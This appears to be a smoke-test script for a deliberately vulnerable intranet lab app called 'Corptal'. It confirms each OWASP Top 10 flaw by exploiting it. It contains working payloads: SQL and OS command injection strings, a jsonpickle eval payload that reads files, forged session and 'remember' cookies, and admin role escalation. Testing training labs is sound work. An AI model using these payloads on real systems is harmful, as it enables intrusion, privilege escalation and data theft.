"""Throwaway smoke test for Corptal — verifies every intended vuln path."""
import base64
from flask.sessions import SecureCookieSessionInterface
import app as A

A.init(); A._write_secret()
ok = lambda n, cond: print(("PASS" if cond else "FAIL"), n)


def forge_session(data):
    s = SecureCookieSessionInterface().get_signing_serializer(A.app)
    return s.dumps(data)


# A05 recon
c = A.app.test_client()
ok("A05 git config", b"corp_a05_git_config_exposed" in c.get("/.git/config").data)
ok("A05 dotenv secret", b"corptal-intranet-prod-secret" in c.get("/.env").data)

# A02 — recover the base64 'password vault' from the exposed staff export
csv = c.get("/export/staff.csv").data.decode()
enc = [l.split(",")[3] for l in csv.splitlines() if l.startswith("svc_backup")][0]
ok("A02 export + decode", base64.b64decode(enc).decode().startswith("FLAG{corp_a02"))

# directory search is parameterized now (NOT injectable — secret must not leak)
ok("A03 directory not SQLi", b"corptal-intranet-prod-secret" not in c.get("/directory", query_string={"q": "x' UNION SELECT k,v,'' FROM app_config-- -"}).data)

# log in as a normal employee
c.post("/login", data={"username": "jdoe", "password": "Summer2024"})

# A03 — OS command injection (Windows smoke: break out of the ( ) | head wrapper so
# the injected command's output is captured; on the Linux container the documented
# payload is `127.0.0.1; cat secret_a03.txt`).
r = c.post("/diagnostics", data={"host": "127.0.0.1 ) & type secret_a03.txt & rem"})
ok("A03 command injection", b"corp_a03_command_injection" in r.data)

# A01 mass assignment — send role=admin in the profile update (jdoe escalates)
r = c.post("/profile", data={"full_name": "John Doe", "role": "admin"})
ok("A01 mass assignment", b"corp_a01_mass_assignment_role" in r.data)
# and the payslip endpoint is now ownership-checked (no longer IDOR)
ok("A01 payslip fixed (403)", c.get("/payslip/503").status_code == 403)

# A04 expense self-approval (submit big claim, then approve own)
c.post("/expenses", data={"amount": "50000", "description": "self deal"})
db = A.get_db()
eid = db.execute("SELECT id FROM expenses WHERE submitter='jdoe' AND status='pending' ORDER BY id DESC").fetchone()["id"]
db.close()
ok("A04 self approval", b"corp_a04_expense_self_approval" in c.get(f"/expenses/approve/{eid}").data)

# A07 — forge the unsigned 'remember' cookie to impersonate the CEO
c2 = A.app.test_client()
c2.set_cookie("remember", base64.b64encode(b"ceo").decode())
ok("A07 remember forge", b"corp_a07_remember_cookie_forged" in c2.get("/profile").data)

# A08 — forge a signed session cookie (SECRET_KEY leaked via A05) with role=admin
c3 = A.app.test_client()
c3.set_cookie("session", forge_session({"username": "attacker", "role": "admin"}))
ok("A08 forged session", b"corp_a08_forged_session_cookie_admin" in c3.get("/admin").data)

# A06 — YAML RCE in admin import (needs admin session)
payload = '{"py/reduce": [{"py/function": "builtins.eval"}, {"py/tuple": ["open(\'secret_a06.txt\').read()"]}]}'
ok("A06 jsonpickle rce",
   b"corp_a06_jsonpickle_rce" in c3.post("/admin/import", data={"data": payload}).data)

# A09 — audit gap (admin session)
ok("A09 no audit trail", b"corp_a09_no_audit_trail" in c3.get("/admin/audit").data)

# A10 — internal target reachable (SSRF destination)
ok("A10 internal target", b"corp_a10_ssrf_internal_hr" in c.get("/internal/hr").data)
print("done")
